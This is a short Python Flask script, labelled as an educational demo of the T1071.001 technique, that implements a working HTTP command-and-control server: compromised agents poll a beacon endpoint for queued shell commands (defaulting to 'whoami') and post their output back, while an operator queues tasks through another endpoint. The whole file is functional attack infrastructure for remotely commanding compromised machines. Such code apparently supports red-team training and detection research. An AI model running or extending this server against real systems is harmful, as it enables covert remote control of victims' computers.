#!/usr/bin/env python3
"""
T1071.001 – HTTP C2 Server (Educational Demo)
Simulates a basic HTTP-based Command & Control server.
Agent polls /tasks endpoint, receives commands, posts results to /results.
"""
from flask import Flask, request, jsonify
import json, threading, queue, time

app  = Flask(__name__)
tasks   = queue.Queue()
results = []

@app.route('/beacon', methods=['GET'])
def beacon():
    """Agent checks in — returns next task if available"""
    task = tasks.get_nowait() if not tasks.empty() else {"id":"noop","cmd":"whoami"}
    return jsonify({"status":"ok","task": task})

@app.route('/results', methods=['POST'])
def collect_result():
    """Agent posts command output"""
    data = request.get_json(force=True)
    results.append(data)
    print(f"[+] Result from agent: {data.get('output','')[:200]}")
    return jsonify({"status":"received"})

@app.route('/task', methods=['POST'])
def add_task():
    """Operator adds a new task"""
    data = request.get_json(force=True)
    tasks.put(data)
    return jsonify({"status":"queued","id": data.get('id')})

@app.route('/results/list', methods=['GET'])
def list_results():
    return jsonify(results)

if __name__ == '__main__':
    print("[*] HTTP C2 Server on http://0.0.0.0:8080")
    print("[*] POST /task  {\"id\":\"1\",\"cmd\":\"id\"}")
    print("[*] GET  /beacon  (agent polls)")
    print("[*] POST /results  (agent posts output)")
    app.run(host='0.0.0.0', port=8080, debug=False)
